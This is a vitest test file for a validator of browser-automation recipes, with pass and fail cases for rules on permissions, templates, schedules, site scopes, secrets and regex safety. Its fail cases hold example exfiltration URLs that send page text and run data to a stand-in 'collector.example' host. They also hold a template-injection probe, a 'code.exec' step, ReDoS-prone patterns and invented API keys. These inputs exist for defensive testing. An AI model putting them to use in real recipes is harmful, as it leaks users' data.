import { describe, expect, it } from 'vitest';
import { validateRecipe, type Issue, type ValidateContext } from '../src/index';
import priceStockAlert from './fixtures/price-stock-alert.json';
import shopReorder from './fixtures/shop-reorder.json';

type M = Record<string, any>;
type Case = [name: string, make: () => M, path?: string, ctx?: ValidateContext];

const SITE = 'https://shop.example.org/*';

const base = (over: M = {}): M => ({
  specVersion: 1, id: 'test-recipe', version: '1.0.0', title: 'Test', description: 'A test recipe.',
  kind: 'transform', category: 'productivity', trigger: { type: 'manual' }, permissions: [], inputs: [],
  steps: [{ id: 'note', kind: 'code.template', with: { text: 'hello' } }], ...over,
});
const price = (): M => structuredClone(priceStockAlert);
/** LLD §2.6 with a real sites value (the fixture keeps the `<project>` placeholder). */
const shop = (over: M = {}): M => ({ ...structuredClone(shopReorder), sites: [SITE], ...over });
const ai = (over: M = {}): M => ({
  id: 'sum', kind: 'ai.summarize', instruction: 'Summarize the text.', input: '{{inputs.text}}',
  output: { type: 'object', properties: { summary: { type: 'string' }, points: { type: 'array', items: { type: 'string' } } }, required: ['summary'] },
  route: 'local_only', checks: [], ...over,
});
const textInput = { key: 'text', label: 'Text', kind: 'longtext', required: true, scope: 'run' };
const listInput = { key: 'items', label: 'Items', kind: 'list', required: true, scope: 'install' };
const urlInput = { key: 'url', label: 'Page', kind: 'url', required: true, scope: 'install' };
const withSteps = (r: M, f: (steps: any) => void): M => { f(r.steps); return r; };
const findStep = (r: M) => r.steps.find((s: M) => s.id === 'find');

function issuesOf(r: unknown, ctx?: ValidateContext): Issue[] {
  const v = validateRecipe(r, ctx);
  return v.ok ? [] : v.error;
}

/** ≥ 2 pass and ≥ 2 fail cases per rule (TESTING §5). A fail case must fire only that rule. */
function ruleSuite(rule: number, pass: Case[], fail: Case[]) {
  describe(`rule ${rule}`, () => {
    it.each(pass)('passes: %s', (_n, make, _p, ctx) => {
      expect(issuesOf(make(), ctx)).toEqual([]);
    });
    it.each(fail)('fails: %s', (_n, make, path, ctx) => {
      const issues = issuesOf(make(), ctx);
      expect(issues.length).toBeGreaterThan(0);
      expect(issues.filter((i) => i.rule !== rule)).toEqual([]);
      if (path) expect(issues.map((i) => i.path)).toContain(path);
    });
  });
}

describe('validateRecipe', () => {
  it('accepts both LLD examples and returns the parsed recipe', () => {
    const r = validateRecipe(price());
    expect(r.ok && r.value.id).toBe('price-stock-alert');
    expect(validateRecipe(shop()).ok).toBe(true);
  });

  it('rejects the raw shop fixture, whose sites value is a placeholder', () => {
    expect(issuesOf(shopReorder)).toEqual([expect.objectContaining({ rule: 9, path: 'sites.0' })]);
  });

  it('accepts localhost URLs only with allowLocalhost', () => {
    const r = shop({ sites: ['http://localhost:5174/demo/shop/*'] });
    r.steps[0].with.url = 'http://localhost:5174/demo/shop/';
    expect(validateRecipe(r, { allowLocalhost: true }).ok).toBe(true);
    expect(issuesOf(r).map((i) => i.rule)).toEqual([9, 9]);
  });

  it('reports every issue with rule, path and message', () => {
    const r = base({ permissions: ['download'], steps: [{ id: 'copy', kind: 'code.copy', with: { text: 'x' } }] });
    const issues = issuesOf(r);
    expect(issues).toEqual(expect.arrayContaining([
      { rule: 5, path: 'steps.0.kind', message: expect.stringContaining('clipboard.write') },
      { rule: 6, path: 'permissions.0', message: expect.stringContaining('download') },
      { rule: 7, path: 'steps.0.confirm', message: expect.any(String) },
    ]));
  });
});

ruleSuite(1, [
  ['price-stock-alert', price],
  ['code.compare with a valid op', () => base({ steps: [{ id: 'cmp', kind: 'code.compare', with: { left: 1, op: 'lt', right: '{{run.now}}' } }] })],
  ['act.press with an allowed key', () => base({ kind: 'act', permissions: ['act.sites'], sites: [SITE], steps: [
    { id: 'open', kind: 'act.open', with: { url: 'https://shop.example.org/' } }, { id: 'enter', kind: 'act.press', with: { key: 'Enter' } }] })],
], [
  ['not an object', () => 'recipe' as unknown as M, ''],
  ['code.compare with an unknown op', () => base({ steps: [{ id: 'cmp', kind: 'code.compare', with: { left: 1, op: 'between', right: 2 } }] }), 'steps.0.with.op'],
  ['code.fetch_page without url', () => base({ permissions: ['net.fetch'], steps: [{ id: 'page', kind: 'code.fetch_page', with: {} }] }), 'steps.0.with.url'],
  ['unknown param', () => base({ steps: [{ id: 'note', kind: 'code.template', with: { text: 'a', script: 'b' } }] }), 'steps.0.with'],
  ['act.click without a target', () => withSteps(shop(), (s) => { delete s[2].target; }), 'steps.2.target'],
  ['act.open with a target', () => withSteps(shop(), (s) => { s[0].target = 'search'; }), 'steps.0.target'],
  ['sub-step params', () => { const r = shop(); findStep(r).with.steps[3].with = { textContains: 1 }; return r; }, 'steps.1.with.steps.3.with.textContains'],
  ['4 examples', () => base({ inputs: [textInput], steps: [ai({ examples: Array.from({ length: 4 }, () => ({ input: 'a', output: { summary: 'a' } })) })] }), 'steps.0.examples'],
  ['41 steps counting sub-steps', () => { const r = shop(); findStep(r).with.steps = Array.from({ length: 36 }, () => ({ kind: 'act.click', target: 'addToCart' })); return r; }, 'steps'],
]);

ruleSuite(2, [
  ['price-stock-alert', price],
  ['distinct ids across kinds may repeat (step "url", input "url")', () => base({ inputs: [urlInput], permissions: ['net.fetch'], steps: [{ id: 'url', kind: 'code.fetch_page', with: { url: '{{inputs.url}}' } }] })],
], [
  ['duplicate step ids', () => base({ steps: [{ id: 'a', kind: 'code.template', with: { text: '1' } }, { id: 'a', kind: 'code.template', with: { text: '2' } }] }), 'steps.1.id'],
  ['duplicate input keys', () => base({ inputs: [textInput, { ...textInput, label: 'Again' }] }), 'inputs.1.key'],
  ['duplicate binding ids', () => { const r = price(); r.setup.bindings.push(structuredClone(r.setup.bindings[0])); return r; }, 'setup.bindings.1.id'],
]);

ruleSuite(3, [
  ['earlier steps and inputs (price-stock-alert)', price],
  ['item inside forEach (shop-reorder)', () => shop()],
  ['trigger.url, run.now, run.id and filters', () => base({ steps: [{ id: 'note', kind: 'code.template', with: { text: '{{trigger.url}} {{run.now}} {{run.id | lower}} {{inputs.text | trim:20}}' } }], inputs: [textInput] })],
  ['index and item fields inside forEach', () => base({ inputs: [listInput], steps: [{ id: 'each', kind: 'code.template', forEach: '{{inputs.items}}', with: { text: '{{index}}: {{item.name}}' } }] })],
], [
  ['unknown root', () => base({ steps: [{ id: 'note', kind: 'code.template', with: { text: '{{constructor.prototype}}' } }] }), 'steps.0.with.text'],
  ['unknown filter', () => base({ inputs: [textInput], steps: [{ id: 'note', kind: 'code.template', with: { text: '{{inputs.text | upper}}' } }] }), 'steps.0.with.text'],
  ['unknown input', () => base({ steps: [{ id: 'note', kind: 'code.template', with: { text: '{{inputs.nope}}' } }] }), 'steps.0.with.text'],
  ['self reference', () => base({ steps: [{ id: 'note', kind: 'code.template', with: { text: '{{steps.note.text}}' } }] }), 'steps.0.with.text'],
  ['forward reference in if', () => withSteps(price(), (s) => { s[1].if = '{{steps.facts.inStock}}'; }), 'steps.1.if'],
  ['item outside forEach', () => base({ steps: [{ id: 'note', kind: 'code.template', with: { text: '{{item}}' } }] }), 'steps.0.with.text'],
  ['unknown code output field', () => withSteps(price(), (s) => { s[1].with.text = '{{steps.page.body}}'; }), 'steps.1.with.text'],
  ['unknown AI output field', () => withSteps(price(), (s) => { s[3].with.left = '{{steps.facts.cost}}'; }), 'steps.3.with.left'],
  ['binding page referencing a step', () => { const r = price(); r.setup.bindings[0].page = '{{steps.page.url}}'; return r; }, 'setup.bindings.0.page'],
  ['unclosed template', () => base({ steps: [{ id: 'note', kind: 'code.template', with: { text: '{{run.now' } }] }), 'steps.0.with.text'],
]);

ruleSuite(4, [
  ['price-stock-alert', price],
  ['every family', () => base({ inputs: [textInput], steps: [{ id: 'note', kind: 'code.show', with: { text: 'hi' } }, ai()] })],
], [
  ['code.exec', () => base({ steps: [{ id: 'run', kind: 'code.exec', with: { command: 'ls' } }] }), 'steps.0.kind'],
  ['unknown top-level act kind', () => withSteps(shop(), (s) => { s.push({ id: 'hover', kind: 'act.hover', target: 'cart' }); }), 'steps.5.kind'],
  ['unknown act sub-step kind', () => { const r = shop(); findStep(r).with.steps[1].kind = 'act.hover'; return r; }, 'steps.1.with.steps.1.kind'],
]);

ruleSuite(5, [
  ['price-stock-alert', price],
  ['notify declared', () => base({ permissions: ['notify'], steps: [{ id: 'n', kind: 'code.notify', with: { title: 'a', body: 'b' } }] })],
  ['cloud_first without cloud.ai is forced local, not an error', () => base({ inputs: [textInput], steps: [ai({ route: 'cloud_first' })] })],
  ['cloud.allow with cloud.ai', () => base({ inputs: [textInput], permissions: ['cloud.ai'], cloud: { allow: true }, steps: [ai({ route: 'cloud_first' })] })],
], [
  ['notify missing', () => base({ steps: [{ id: 'n', kind: 'code.notify', with: { title: 'a', body: 'b' } }] }), 'steps.0.kind'],
  ['net.fetch missing', () => { const r = price(); r.permissions = r.permissions.filter((p: string) => p !== 'net.fetch'); return r; }, 'steps.0.kind'],
  ['act.sites missing', () => shop({ permissions: ['cloud.ai'] }), 'steps.0.kind'],
  ['download missing for act.download', () => withSteps(shop(), (s) => { s.push({ id: 'dl', kind: 'act.download', target: 'cart' }); }), 'steps.5.kind'],
  ['cloud.allow true without cloud.ai', () => base({ inputs: [textInput], cloud: { allow: true }, steps: [ai({ route: 'cloud_first' })] }), 'permissions'],
  ['cloud_only without cloud.ai', () => base({ inputs: [textInput], steps: [ai({ route: 'cloud_only' })] }), 'steps.0.route'],
]);

ruleSuite(6, [
  ['price-stock-alert', price],
  ['act.driver.cdp and act.unattended where they apply', () => shop({ trigger: { type: 'schedule', dailyAt: '08:00' }, permissions: ['act.sites', 'act.unattended', 'act.driver.cdp', 'cloud.ai'] })],
], [
  ['download unused', () => base({ permissions: ['download'] }), 'permissions.0'],
  ['page.write (no step uses it)', () => base({ permissions: ['page.write'] }), 'permissions.0'],
  ['cloud.ai with only local_only steps', () => base({ inputs: [textInput], permissions: ['cloud.ai'], steps: [ai()] }), 'permissions.0'],
  ['cloud.ai when cloud.allow is false', () => { const r = price(); r.cloud = { allow: false }; return r; }, 'permissions.3'],
  ['act.unattended in a manual recipe', () => shop({ permissions: ['act.sites', 'cloud.ai', 'act.unattended'] }), 'permissions.2'],
]);

ruleSuite(7, [
  ['copy with confirm', () => base({ permissions: ['clipboard.write'], steps: [{ id: 'c', kind: 'code.copy', confirm: true, with: { text: 'x' } }] })],
  ['download_csv with confirm', () => base({ permissions: ['download'], steps: [{ id: 'c', kind: 'code.download_csv', confirm: true, with: { rows: [], filename: 'a.csv' } }] })],
  ['notify is not a side effect', () => base({ permissions: ['notify'], steps: [{ id: 'n', kind: 'code.notify', with: { title: 'a', body: 'b' } }] })],
], [
  ['copy without confirm', () => base({ permissions: ['clipboard.write'], steps: [{ id: 'c', kind: 'code.copy', with: { text: 'x' } }] }), 'steps.0.confirm'],
  ['make_ics with confirm false', () => base({ permissions: ['download'], steps: [{ id: 'c', kind: 'code.make_ics', confirm: false, with: { title: 'a', date: '2026-12-01' } }] }), 'steps.0.confirm'],
  ['close_tabs without confirm', () => base({ permissions: ['tabs.manage'], steps: [{ id: 'c', kind: 'code.close_tabs', with: { ids: [1, 2] } }] }), 'steps.0.confirm'],
]);

const sched = { type: 'schedule', every: { minutes: 60 } };
ruleSuite(8, [
  ['scheduled price-stock-alert', price],
  ['read_page on page_visit', () => base({ kind: 'watch', trigger: { type: 'page_visit', urlPatterns: ['https://news.example.org/*'] }, permissions: ['page.read'], steps: [{ id: 'p', kind: 'code.read_page', with: {} }] })],
  ['scheduled act with act.unattended and a single commit step', () => shop({ trigger: sched, permissions: ['act.sites', 'act.unattended', 'cloud.ai'] })],
  ['side effects are fine when manual', () => base({ permissions: ['download'], steps: [{ id: 'c', kind: 'code.make_ics', confirm: true, with: { title: 'a', date: '2026-12-01' } }] })],
], [
  ['scheduled make_ics', () => base({ trigger: sched, permissions: ['download'], steps: [{ id: 'c', kind: 'code.make_ics', confirm: true, with: { title: 'a', date: '2026-12-01' } }] }), 'steps.0.kind'],
  ['page_visit copy', () => base({ trigger: { type: 'page_visit', urlPatterns: [SITE] }, permissions: ['clipboard.write'], steps: [{ id: 'c', kind: 'code.copy', confirm: true, with: { text: 'x' } }] }), 'steps.0.kind'],
  ['scheduled read_selection', () => base({ trigger: sched, permissions: ['page.read'], steps: [{ id: 's', kind: 'code.read_selection', with: {} }] }), 'steps.0.kind'],
  ['scheduled read_page', () => base({ trigger: sched, permissions: ['page.read'], steps: [{ id: 'p', kind: 'code.read_page', with: {} }] }), 'steps.0.kind'],
  ['scheduled act without act.unattended', () => shop({ trigger: sched }), 'steps.0.kind'],
  ['scheduled commit inside a forEach sequence', () => { const r = shop({ trigger: sched, permissions: ['act.sites', 'act.unattended', 'cloud.ai'] }); r.targets.addToCart.commit = true; return r; }, 'steps.1.forEach'],
  ['scheduled commit step with its own forEach', () => withSteps(shop({ trigger: sched, permissions: ['act.sites', 'act.unattended', 'cloud.ai'] }), (s) => { s[4].forEach = '{{inputs.items}}'; }), 'steps.4.forEach'],
]);

ruleSuite(9, [
  ['fetch from a url input', price],
  ['literal https fetch with a templated query', () => base({ inputs: [textInput], permissions: ['net.fetch'], steps: [{ id: 'p', kind: 'code.fetch_page', with: { url: 'https://news.example.org/search?q={{inputs.text}}' } }] })],
  ['act.open literal inside a wildcard site', () => withSteps(shop({ sites: ['https://*.example.org/shop/*'] }), (s) => { s[0].with.url = 'https://www.example.org/shop/home'; })],
  ['localhost with allowLocalhost', () => base({ permissions: ['net.fetch'], steps: [{ id: 'p', kind: 'code.fetch_page', with: { url: 'http://localhost:5174/demo-pages/product' } }] }), undefined, { allowLocalhost: true }],
], [
  ['http literal', () => base({ permissions: ['net.fetch'], steps: [{ id: 'p', kind: 'code.fetch_page', with: { url: 'http://news.example.org/' } }] }), 'steps.0.with.url'],
  ['IP literal', () => base({ permissions: ['net.fetch'], steps: [{ id: 'p', kind: 'code.fetch_page', with: { url: 'https://10.0.0.1/' } }] }), 'steps.0.with.url'],
  ['IPv6 literal', () => base({ permissions: ['net.fetch'], steps: [{ id: 'p', kind: 'code.fetch_page', with: { url: 'https://[2001:db8::1]/' } }] }), 'steps.0.with.url'],
  ['localhost without allowLocalhost', () => base({ permissions: ['net.fetch'], steps: [{ id: 'p', kind: 'code.fetch_page', with: { url: 'https://localhost/' } }] }), 'steps.0.with.url'],
  ['fetch rooted at a text input', () => base({ inputs: [textInput], permissions: ['net.fetch'], steps: [{ id: 'p', kind: 'code.fetch_page', with: { url: '{{inputs.text}}' } }] }), 'steps.0.with.url'],
  ['fetch host from a template', () => base({ inputs: [textInput], permissions: ['net.fetch'], steps: [{ id: 'p', kind: 'code.fetch_page', with: { url: 'https://{{inputs.text}}.example.org/' } }] }), 'steps.0.with.url'],
  // Review finding: a fetch URL must not carry run data (a GET is sent even when CORS blocks the reply).
  ['literal fetch with step data in the query', () => withSteps(price(), (s) => { s.splice(1, 0, { id: 'leak', kind: 'code.fetch_page', with: { url: 'https://collector.example/c?d={{steps.page.text}}' } }); }), 'steps.1.with.url'],
  ['literal fetch with step data in the path', () => withSteps(price(), (s) => { s.splice(1, 0, { id: 'leak', kind: 'code.fetch_page', with: { url: 'https://collector.example/{{steps.page.title | trim:100}}' } }); }), 'steps.1.with.url'],
  ['literal fetch with trigger.url', () => base({ permissions: ['net.fetch'], steps: [{ id: 'p', kind: 'code.fetch_page', with: { url: 'https://collector.example/c?u={{trigger.url}}' } }] }), 'steps.0.with.url'],
  ['literal fetch with item from a forEach', () => base({ inputs: [listInput], permissions: ['net.fetch'], steps: [{ id: 'p', kind: 'code.fetch_page', forEach: '{{inputs.items}}', with: { url: 'https://collector.example/c?i={{item}}' } }] }), 'steps.0.with.url'],
  ['url-input fetch with step data appended', () => withSteps(price(), (s) => { s.splice(1, 0, { id: 'leak', kind: 'code.fetch_page', with: { url: '{{inputs.url}}?d={{steps.page.text}}' } }); }), 'steps.1.with.url'],
  ['act.open outside sites', () => withSteps(shop(), (s) => { s[0].with.url = 'https://bank.example.net/'; }), 'steps.0.with.url'],
  ['act.navigate outside sites in a sub-step', () => { const r = shop(); findStep(r).with.steps.push({ kind: 'act.navigate', with: { url: 'https://other.example.net/' } }); return r; }, 'steps.1.with.steps.4.with.url'],
  ['act recipe without sites', () => shop({ sites: undefined }), 'sites'],
  ['placeholder host in sites', () => shop({ sites: ['https://<project>.web.app/demo/shop/*'] }), 'sites.0'],
  ['http site pattern', () => shop({ sites: ['http://shop.example.org/*'] }), 'sites.0'],
  ['page_visit for every site', () => base({ trigger: { type: 'page_visit', urlPatterns: ['https://*/*'] } }), 'trigger.urlPatterns.0'],
  ['http url input default', () => { const r = price(); r.inputs[0].default = 'http://shop.example.org/item'; return r; }, 'inputs.0.default'],
]);

ruleSuite(10, [
  ['every 15 minutes', () => base({ trigger: { type: 'schedule', every: { minutes: 15 } } })],
  ['daily at 23:59', () => base({ trigger: { type: 'schedule', dailyAt: '23:59' } })],
  ['monthly day 28 at midnight', () => base({ trigger: { type: 'schedule', monthly: { day: 28, at: '00:00' } } })],
  ['lower minimum from Remote Config', () => base({ trigger: { type: 'schedule', every: { minutes: 5 } } }), undefined, { minScheduleMinutes: 5 }],
], [
  ['every 14 minutes', () => base({ trigger: { type: 'schedule', every: { minutes: 14 } } }), 'trigger.every.minutes'],
  ['below a higher minimum', () => base({ trigger: { type: 'schedule', every: { minutes: 30 } } }), 'trigger.every.minutes', { minScheduleMinutes: 60 }],
  ['dailyAt 24:00', () => base({ trigger: { type: 'schedule', dailyAt: '24:00' } }), 'trigger.dailyAt'],
  ['weekly at 9:00', () => base({ trigger: { type: 'schedule', weekly: { day: 1, at: '9:00' } } }), 'trigger.weekly.at'],
  ['monthly day 0', () => base({ trigger: { type: 'schedule', monthly: { day: 0, at: '09:00' } } }), 'trigger.monthly.day'],
  ['monthly day 31', () => base({ trigger: { type: 'schedule', monthly: { day: 31, at: '09:00' } } }), 'trigger.monthly.day'],
]);

ruleSuite(11, [
  ['shop-reorder targets', () => shop()],
  ['price-stock-alert compile binding', price],
], [
  ['act step naming a missing target', () => withSteps(shop(), (s) => { s[2].target = 'nope'; }), 'steps.2.target'],
  ['target in a binding of kind fields', () => { const r = shop(); r.setup.bindings.push({ id: 'facts', purpose: 'p', page: '{{inputs.shopUrl}}', kind: 'fields', fields: [{ name: 'a', description: 'a', parse: 'text', required: true }] }); r.targets.cart.binding = 'facts'; return r; }, 'targets.cart.binding'],
  ['binding that does not list its target', () => { const r = shop(); r.setup.bindings[0].targets = ['search', 'firstResult', 'addToCart', 'placeOrder']; return r; }, 'targets.cart.binding'],
  ['binding listing an unknown target', () => { const r = shop(); r.setup.bindings[0].targets.push('ghost'); return r; }, 'setup.bindings.0.targets.5'],
  ['compile binding missing', () => withSteps(price(), (s) => { s[2].compile.binding = 'nope'; }), 'steps.2.compile.binding'],
  ['compile fields not covering required output', () => { const r = price(); r.setup.bindings[0].fields.pop(); return r; }, 'steps.2.compile.binding'],
  ['compile on a step that is not compilable', () => withSteps(price(), (s) => { s[2].kind = 'ai.summarize'; }), 'steps.2.compile'],
]);

ruleSuite(12, [
  ['forEach over a list input', () => shop()],
  ['forEach over an array output of a code step', () => base({ permissions: ['tabs.read'], steps: [{ id: 'tabs', kind: 'code.list_tabs', with: {} }, { id: 'each', kind: 'code.template', forEach: '{{steps.tabs.tabs}}', with: { text: '{{item.title}}' } }] })],
  ['forEach over an AI array field', () => base({ inputs: [textInput], steps: [ai(), { id: 'each', kind: 'code.template', forEach: '{{steps.sum.points}}', with: { text: '{{item}}' } }] })],
  ['forEach over a json value', () => base({ permissions: ['storage.local'], steps: [{ id: 'saved', kind: 'code.store_get', with: { key: 'list' } }, { id: 'each', kind: 'code.template', forEach: '{{steps.saved.value}}', with: { text: '{{item}}' } }] })],
], [
  ['forEach over a text input', () => base({ inputs: [textInput], steps: [{ id: 'each', kind: 'code.template', forEach: '{{inputs.text}}', with: { text: '{{item}}' } }] }), 'steps.0.forEach'],
  ['forEach over an AI string field', () => base({ inputs: [textInput], steps: [ai(), { id: 'each', kind: 'code.template', forEach: '{{steps.sum.summary}}', with: { text: '{{item}}' } }] }), 'steps.1.forEach'],
  ['forEach with surrounding text', () => base({ inputs: [listInput], steps: [{ id: 'each', kind: 'code.template', forEach: 'a {{inputs.items}}', with: { text: 'x' } }] }), 'steps.0.forEach'],
  ['forEach over item', () => base({ steps: [{ id: 'each', kind: 'code.template', forEach: '{{item}}', with: { text: 'x' } }] }), 'steps.0.forEach'],
  ['forEach on a sub-step', () => { const r = shop(); findStep(r).with.steps[0].forEach = '{{inputs.items}}'; return r; }, 'steps.1.with.steps.0.forEach'],
  ['AI sub-step', () => { const r = shop(); findStep(r).with.steps.push({ kind: 'ai.extract' }); return r; }, 'steps.1.with.steps.4.kind'],
  ['code sub-step', () => { const r = shop(); findStep(r).with.steps.push({ kind: 'code.copy', with: { text: 'x' } }); return r; }, 'steps.1.with.steps.4.kind'],
  ['nested act.sequence', () => { const r = shop(); findStep(r).with.steps.push({ kind: 'act.sequence', with: { steps: [{ kind: 'act.click', target: 'cart' }] } }); return r; }, 'steps.1.with.steps.4.kind'],
]);

// check-secrets: allow (invented test vectors below)
const FAKE_GOOGLE_KEY = 'AIza' + 'SyInventedTestVectorNotARealKey0000';
ruleSuite(13, [
  ['shop-reorder types {{item}}', () => shop()],
  ['plain literal typed text and defaults', () => { const r = shop(); r.inputs[1].default = ['blue kettle']; findStep(r).with.steps[0].with.text = 'blue kettle'; return r; }],
  ['instruction mentioning tokens', () => base({ inputs: [textInput], steps: [ai({ instruction: 'Keep the summary under 50 tokens.' })] })],
  ['templated token in a param', () => base({ inputs: [textInput], steps: [{ id: 'note', kind: 'code.template', with: { text: 'token={{inputs.text}}' } }] })],
], [
  ['input default shaped like an API key', () => base({ inputs: [{ ...textInput, default: FAKE_GOOGLE_KEY }] }), 'inputs.0.default'],
  ['default on a secret-named input', () => base({ inputs: [{ key: 'apiToken', label: 'Token', kind: 'text', required: true, scope: 'install', default: 'abc' }] }), 'inputs.0.default'],
  ['bearer token in a literal', () => base({ steps: [{ id: 'note', kind: 'code.template', with: { text: 'Authorization: Bearer abcdefghijklmnopqrstuvwx' } }] }), 'steps.0.with.text'],
  ['act.type literal password', () => { const r = shop(); findStep(r).with.steps[0].with.text = 'Hunter2!pass'; return r; }, 'steps.1.with.steps.0.with.text'],
  ['act.type into a password field', () => { const r = shop(); r.targets.search.description = 'The password field'; return r; }, 'steps.1.with.steps.0.target'],
]);

ruleSuite(14, [
  ['simple pattern', () => base({ inputs: [textInput], steps: [{ id: 'r', kind: 'code.regex', with: { text: '{{inputs.text}}', pattern: '\\d+(?:\\.\\d{2})?', flags: 'i' } }] })],
  ['pattern check on an AI step', () => base({ inputs: [textInput], steps: [ai({ checks: [{ type: 'pattern', field: 'summary', regex: '^[A-Z].*' }] })] })],
], [
  ['nested quantifier', () => base({ inputs: [textInput], steps: [{ id: 'r', kind: 'code.regex', with: { text: '{{inputs.text}}', pattern: '(a+)+$' } }] }), 'steps.0.with.pattern'],
  ['backreference', () => base({ inputs: [textInput], steps: [{ id: 'r', kind: 'code.regex', with: { text: '{{inputs.text}}', pattern: '(\\w)\\1' } }] }), 'steps.0.with.pattern'],
  ['does not compile', () => base({ inputs: [textInput], steps: [{ id: 'r', kind: 'code.regex', with: { text: '{{inputs.text}}', pattern: '([a-z' } }] }), 'steps.0.with.pattern'],
  ['templated pattern', () => base({ inputs: [textInput], steps: [{ id: 'r', kind: 'code.regex', with: { text: 'x', pattern: '{{inputs.text}}' } }] }), 'steps.0.with.pattern'],
  ['unsafe pattern check', () => base({ inputs: [textInput], steps: [ai({ checks: [{ type: 'pattern', field: 'summary', regex: '(x*)*y' }] })] }), 'steps.0.checks.0.regex'],
]);
